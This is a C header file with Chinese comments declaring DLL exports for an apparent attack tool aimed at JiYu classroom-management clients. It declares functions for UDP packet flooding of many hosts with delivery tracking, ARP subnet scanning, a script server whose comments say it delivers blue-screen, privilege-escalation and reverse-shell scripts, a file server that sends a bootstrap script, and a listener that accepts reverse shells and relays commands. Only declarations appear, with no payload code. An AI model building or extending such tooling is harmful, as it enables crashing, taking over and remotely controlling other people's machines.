#pragma once

// winsock2.h 必须先于 windows.h：否则 windows.h 会拉进旧的 winsock.h，
// 之后 ws2tcpip.h 里的 MULTICAST_MODE_TYPE 等定义就找不到（上游工程靠
// stdafx.h 保证了这个顺序，这里没有预编译头，只能自己写在最前面）。
#ifndef _WIN32_WINNT
#define _WIN32_WINNT 0x0601
#endif

#include <winsock2.h>
#include <windows.h>

// 给 Python 调用的导出接口。结构体与回调都用固定宽度，x86 与 x64 一致。
#ifdef __cplusplus
extern "C" {
#endif

typedef struct JiyuNetHost
{
    wchar_t ip[16];
    wchar_t mac[18];
} JiyuNetHost;

typedef void(__stdcall* JiyuNetProgress)(int done, int total, void* user);
typedef void(__stdcall* JiyuNetRoundProgress)(int round, int total, void* user);

// 单个目标的送达判定与 Python 侧 DeliveryState 一一对应。
#define JIYU_DELIVERY_DELIVERED 0
#define JIYU_DELIVERY_REJECTED 1
#define JIYU_DELIVERY_UNREACHABLE 2
#define JIYU_DELIVERY_NO_RESPONSE 3

typedef struct JiyuNetDelivery
{
    char host[16];
    int sent;
    int state;
    char detail[128];
} JiyuNetDelivery;

// 一条待发送的报文。上游把 4 条基础报文放在 basePack 数组里，这里用同样的
// 形态让 C++ 侧一次拿全，轮次与间隔都在 C++ 内控制。
typedef struct JiyuNetPayload
{
    const void* data;
    int length;
} JiyuNetPayload;

__declspec(dllexport) const wchar_t* __stdcall JiyuNetVersion(void);

// 对应上游 JyUdpAttack::SendThread：把报文发到多个地址，重复 loops 轮。
// 与上游的差别是复用同一个 socket（上游每个包新开一个），返回成功条数。
__declspec(dllexport) int __stdcall JiyuNetSendBatch(const JiyuNetPayload* payloads,
                                                    int payloadCount,
                                                    const char* const* hosts, int hostCount,
                                                    unsigned short port, int loops,
                                                    int intervalMs, volatile LONG* cancel);

// 带送达判定的发送：为每个目标建立已连接 UDP 套接字，先看 ICMP 端口不可达，
// 再对没有反馈的目标做 ICMP 回显与 ARP 缓存检查。返回总发送条数。
__declspec(dllexport) int __stdcall JiyuNetSendTracked(
    const JiyuNetPayload* payloads, int payloadCount, const char* const* hosts, int hostCount,
    unsigned short port, int loops, int intervalMs, volatile LONG* cancel,
    JiyuNetDelivery* out, int capacity, JiyuNetRoundProgress progress, void* user);

// 对应上游 JyUdpAttack::ScanNetworkIPThread：多线程 SendARP 扫一段地址。
// hosts 是已经展开好的地址数组，结果写进 out，返回找到的条数。
__declspec(dllexport) int __stdcall JiyuNetScanARP(const wchar_t* localIp,
                                                   const wchar_t* const* hosts, int hostCount,
                                                   JiyuNetHost* out, int capacity,
                                                   JiyuNetProgress progress, void* user,
                                                   volatile LONG* cancel);

// 临时脚本服务：任何 GET 都回同一份 body，目标取走后 Served 返回 1。
// 用于蓝屏、提权与反弹终端；文件传送仍走带目录与流式发送的专用服务。
__declspec(dllexport) void* __stdcall JiyuScriptServerStart(const char* bindHost,
                                                           unsigned short port,
                                                           const void* body, int length,
                                                           int* outPort);
// 带路径校验的版本：只有 GET 的 path 与传入值一致才返回脚本。
__declspec(dllexport) void* __stdcall JiyuScriptServerStartEx(
    const char* bindHost, unsigned short port, const void* body, int length,
    const char* path, int* outPort);
__declspec(dllexport) int __stdcall JiyuScriptServerServed(void* handle);
__declspec(dllexport) int __stdcall JiyuScriptServerServedCount(void* handle);
__declspec(dllexport) int __stdcall JiyuScriptServerSetBody(void* handle, const void* body,
                                                           int length);
__declspec(dllexport) void __stdcall JiyuScriptServerStop(void* handle);

// 临时文件服务：与 Python 侧 FileTransferServer 的 URL 约定一致，
// /b/<token> 回引导脚本，/f/<token>/<index> 流式发送第 index 个文件。
typedef struct JiyuFileServerStatus
{
    int requestedStage; // 0 未访问、1 已取脚本、2 已开始下载
    int servedCount;
    long long bytesSent;
    int errorCode;
} JiyuFileServerStatus;

__declspec(dllexport) void* __stdcall JiyuFileServerCreate(
    const char* bindHost, unsigned short port, const char* token,
    const wchar_t* const* paths, const long long* sizes, int count, int* outPort);
__declspec(dllexport) int __stdcall JiyuFileServerSetScript(void* handle, const void* body,
                                                           int length);
__declspec(dllexport) int __stdcall JiyuFileServerStart(void* handle);
__declspec(dllexport) int __stdcall JiyuFileServerGetStatus(
    void* handle, JiyuFileServerStatus* status);
__declspec(dllexport) void __stdcall JiyuFileServerStop(void* handle);

// 反弹终端 TCP 会话：目标主动连回后的 accept/recv/send 与连接替换。
__declspec(dllexport) void* __stdcall JiyuShellServerStart(const char* bindHost,
                                                           unsigned short port,
                                                           int* outPort);
__declspec(dllexport) int __stdcall JiyuShellServerConnected(void* handle);
__declspec(dllexport) int __stdcall JiyuShellServerAddress(void* handle, char* buffer,
                                                           int capacity);
__declspec(dllexport) int __stdcall JiyuShellServerPoll(void* handle, char* buffer,
                                                        int capacity);
__declspec(dllexport) int __stdcall JiyuShellServerSend(void* handle, const char* text,
                                                        int length);
__declspec(dllexport) void __stdcall JiyuShellServerStop(void* handle);

#ifdef __cplusplus
}
#endif
